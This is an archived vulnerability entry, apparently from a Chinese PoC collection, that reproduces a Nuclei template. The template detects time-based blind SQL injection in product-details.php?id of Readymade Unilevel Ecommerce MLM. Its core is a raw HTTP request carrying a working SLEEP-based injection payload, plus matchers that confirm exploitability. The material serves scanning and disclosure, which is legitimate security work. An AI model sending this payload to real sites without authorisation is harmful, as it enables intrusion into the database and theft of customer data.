---
title: 'readymade-unilevel-sqli: Readymade Unilevel Ecommerce MLM - SQL Injection'
cve: ''
severity: 高危
type: ''
vendor: i-netsolution
product: Readymade Unilevel Ecommerce MLM
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/readymade-unilevel-sqli.yaml
biupoc_url: https://poc.biu.life/ti/AAfO57WuvjXPKVtuHqp_giosD4MSgfpKF2ShxuOeET8vNy7paCRx4E3RvMMcVpsD_BeuDlfnn6VosU0iGgZn8PqZ6okIICXIbPGbiE398aI4T_DL3Q
references:
- https://github.com/projectdiscovery/nuclei-templates
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v9.9.4
- https://github.com/projectdiscovery/nuclei-templates/issues/10988
- https://mlmreadymade.com/
- https://phpmlmsoftware.com/unilevel-e-commerce-mlm.html
---

# readymade-unilevel-sqli: Readymade Unilevel Ecommerce MLM - SQL Injection

> 数据来源：[BiuPoC](https://poc.biu.life/ti/AAfO57WuvjXPKVtuHqp_giosD4MSgfpKF2ShxuOeET8vNy7paCRx4E3RvMMcVpsD_BeuDlfnn6VosU0iGgZn8PqZ6okIICXIbPGbiE398aI4T_DL3Q) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Readymade Unilevel Ecommerce MLM
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Readymade Unilevel Ecommerce software has sql vulnerability in product-details.php?id

## PoC

```yaml
id: readymade-unilevel-sqli

info:
  name: Readymade Unilevel Ecommerce MLM - SQL Injection
  author: s4e-io
  severity: high
  description: |
    Readymade Unilevel Ecommerce software has sql vulnerability in product-details.php?id
  reference:
    - https://packetstormsecurity.com/files/179886/ReadyMade-Unilevel-Ecommerce-MLM-Blind-SQL-Injection-Cross-Site-Scripting.html
  classification:
    cwe-id: CWE-89
  metadata:
    vendor: i-netsolution
    product: readymade-unilevel-ecommerce
  tags: time-based-sqli,ecommerce,readymade,sqli,vuln

http:
  - raw:
      - |
        @timeout: 30s
        GET /product-details.php?id=1%20AND%20(SELECT%206812%20FROM%20(SELECT(SLEEP(6)))DddL) HTTP/1.1
        Host: {{Hostname}}

    matchers:
      - type: dsl
        dsl:
          - "duration>=6"
          - "status_code == 200"
          - 'contains(content_type,"text/html")'
          - 'contains_all(body, "user_login_id", "Products</a>")'
        condition: and
# digest: 490a0046304402205795d13952338ebb29f777dc12ba389c09209dd2da419bec307dd476d8b67f8c022009e7c5c64310899225645bc45e93e44b8b35d594a64281abe99efce77796c71b:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_readymade-unilevel-sqli-readymade-unilevel-ecommerce-mlm-sql-injection.yaml`](../../pocs/2025/2025_readymade-unilevel-sqli-readymade-unilevel-ecommerce-mlm-sql-injection.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/readymade-unilevel-sqli.yaml
- https://github.com/projectdiscovery/nuclei-templates
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v9.9.4
- https://github.com/projectdiscovery/nuclei-templates/issues/10988
- https://mlmreadymade.com/
- https://phpmlmsoftware.com/unilevel-e-commerce-mlm.html
